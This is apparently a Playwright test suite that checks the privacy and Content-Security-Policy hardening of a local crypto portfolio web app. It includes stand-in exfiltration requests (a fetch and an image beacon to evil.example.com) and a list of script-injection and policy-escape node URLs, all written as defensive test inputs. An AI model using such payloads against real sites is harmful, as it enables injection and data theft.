const { chromium, fresh, t, results } = require('./harness');
const JOURNEY = require('./journey.json');
(async () => {
const browser = await chromium.launch({args:['--no-sandbox']});

console.log('\n[8] privacy, after hardening');
{
  const ctx = await browser.newContext();
  const seen = [];
  await ctx.route('**/*', async r => {
    const u = r.request().url();
    if(!u.startsWith('http://localhost')) seen.push(u);
    if(u.includes('coingecko')){
      if(u.includes('market_chart')) return r.fulfill({json:{prices:[[Date.now(),40000]]}});
      if(u.includes('coins/markets')) return r.fulfill({json:[]});
      return r.fulfill({json:require('./harness').PRICES});
    }
    if(u.includes('mempool.space')) return r.fulfill({json:{
      chain_stats:{funded_txo_sum:900000,spent_txo_sum:100000,tx_count:7},
      mempool_stats:{funded_txo_sum:0,spent_txo_sum:0,tx_count:0}}});
    if(u.startsWith('http://localhost')) return r.continue();
    return r.abort();
  });
  const page = await ctx.newPage();
  const errs=[]; page.on('pageerror',e=>errs.push(e.message));
  // a repeat buy that started on a very specific date
  const j = JSON.parse(JSON.stringify(JOURNEY));
  j.holdings[2].schedules[0].start = '2026-03-17';
  await page.addInitScript(s=>localStorage.setItem('assay:v1',s), JSON.stringify(j));
  await page.goto('http://localhost:8731/index.html',{waitUntil:'networkidle'});
  await page.waitForTimeout(1200);

  const hosts=[...new Set(seen.map(u=>new URL(u).host))];
  console.log('      hosts:', hosts.join(', ')||'(none)');
  t('google fonts no longer contacted', !hosts.some(h=>h.includes('google')||h.includes('gstatic')),
    hosts.join(','));
  t('only the two api hosts', hosts.every(h=>['api.coingecko.com','mempool.space'].includes(h)),
    hosts.join(','));

  const chart = seen.find(u=>u.includes('market_chart'));
  const days = chart && new URL(chart).searchParams.get('days');
  console.log('      history window requested: days='+days);
  const exact = Math.ceil((Date.now()-new Date('2026-03-17T00:00:00Z'))/86400000)+2;
  t('history window is a coarse step', ['30','90','180','365','730','1095','1825','3650'].includes(days), days);
  t('it does not reveal the first buy date', String(exact)!==days, 'exact would be '+exact);
  t('no errors after hardening', errs.length===0, errs.join(' | '));

  // the policy itself
  const csp = await page.evaluate(()=>{
    const m=document.querySelector('meta[http-equiv="Content-Security-Policy"]');
    return m?m.getAttribute('content'):null; });
  t('a content policy is present', !!csp);
  t('connect-src is locked to the two apis',
    /connect-src 'self' https:\/\/api\.coingecko\.com https:\/\/mempool\.space;/.test(csp||''), csp);
  t('no font host while fonts are off', !/fonts\.g/.test(csp||''), csp);
  t('default-src is none', /default-src 'none'/.test(csp||''));
  t('object and base locked', /object-src 'none'/.test(csp||'') && /base-uri 'none'/.test(csp||''));
  await ctx.close();
}

console.log('\n[9] the policy actually blocks exfiltration');
{
  const {ctx,page} = await fresh(browser, JOURNEY);
  const blocked = await page.evaluate(async () => {
    try{ await fetch('https://evil.example.com/steal?x=1'); return 'allowed'; }
    catch(e){ return 'blocked'; }
  });
  t('a fetch to an unknown host is blocked', blocked==='blocked', blocked);
  const img = await page.evaluate(() => new Promise(res => {
    const i=new Image();
    i.onload=()=>res('allowed'); i.onerror=()=>res('blocked');
    i.src='https://evil.example.com/p.gif?d=1';
    setTimeout(()=>res('blocked'),1500);
  }));
  t('an image beacon is blocked', img==='blocked', img);
  await ctx.close();
}

console.log('\n[10] your own node');
{
  const ctx = await browser.newContext();
  const seen=[];
  await ctx.route('**/*', async r => {
    const u=r.request().url();
    if(!u.startsWith('http://localhost')) seen.push(u);
    if(u.includes('umbrel.local')) return r.fulfill({json:{
      chain_stats:{funded_txo_sum:777000,spent_txo_sum:0,tx_count:3},
      mempool_stats:{funded_txo_sum:0,spent_txo_sum:0,tx_count:0}}});
    if(u.includes('coingecko')) return r.fulfill({json:require('./harness').PRICES});
    if(u.startsWith('http://localhost')) return r.continue();
    return r.abort();
  });
  const page = await ctx.newPage();
  const errs=[]; page.on('pageerror',e=>errs.push(e.message));
  const j = JSON.parse(JSON.stringify(JOURNEY));
  j.node = 'https://umbrel.local/api';
  await page.addInitScript(s=>localStorage.setItem('assay:v1',s), JSON.stringify(j));
  await page.goto('http://localhost:8731/index.html',{waitUntil:'networkidle'});
  await page.waitForTimeout(900);
  t('address goes to the chosen node', seen.some(u=>u.includes('umbrel.local')),
    seen.join(' '));
  t('mempool.space never contacted', !seen.some(u=>u.includes('mempool.space')),
    seen.filter(u=>u.includes('mempool')).join(' '));
  const csp = await page.evaluate(()=>document.querySelector('meta[http-equiv="Content-Security-Policy"]').getAttribute('content'));
  t('policy admits only that one extra host', csp.includes('https://umbrel.local'), csp);
  t('and nothing beyond its origin', !csp.includes('umbrel.local/api'), csp);
  t('own-node run is clean', errs.length===0, errs.join(' | '));
  await ctx.close();
}

console.log('\n[11] a hostile node url cannot rewrite the policy');
for(const [name, bad] of [
  ['script injection',  "https://a.com/api\" onload=\"alert(1)"],
  ['policy escape',     "https://a.com;connect-src *"],
  ['plain http',        "http://a.com/api"],
  ['javascript scheme', "javascript:alert(1)"],
  ['data scheme',       "data:text/html,<script>alert(1)</script>"],
  ['quote break',       "https://a.com'\"><meta http-equiv=refresh content=0>"],
  ['overlong',          'https://'+'a'.repeat(300)+'.com']
]){
  const ctx = await browser.newContext();
  await ctx.route('**/api.coingecko.com/**', r=>r.fulfill({json:require('./harness').PRICES}));
  await ctx.route('**/mempool.space/**', r=>r.fulfill({json:{
    chain_stats:{funded_txo_sum:0,spent_txo_sum:0,tx_count:0},
    mempool_stats:{funded_txo_sum:0,spent_txo_sum:0,tx_count:0}}}));
  const page = await ctx.newPage();
  const errs=[]; page.on('pageerror',e=>errs.push(e.message));
  await page.addInitScript(s=>localStorage.setItem('assay:v1',s),
    JSON.stringify({v:4,node:bad,holdings:[]}));
  await page.goto('http://localhost:8731/index.html',{waitUntil:'networkidle'});
  await page.waitForTimeout(250);
  const csp = await page.evaluate(()=>{
    const m=document.querySelector('meta[http-equiv="Content-Security-Policy"]');
    return m?m.getAttribute('content'):''; });
  const clean = /connect-src 'self' https:\/\/api\.coingecko\.com https:\/\/mempool\.space;/.test(csp)
             && !csp.includes('*') && !csp.includes('<');
  t('rejected: '+name, clean && errs.length===0, csp.slice(0,120));
  await ctx.close();
}

await browser.close();
const bad = results.filter(r=>!r.pass);
console.log('\n'+(bad.length? bad.length+' FAILED of '+results.length : 'all '+results.length+' passed'));
process.exit(bad.length?1:0);
})();
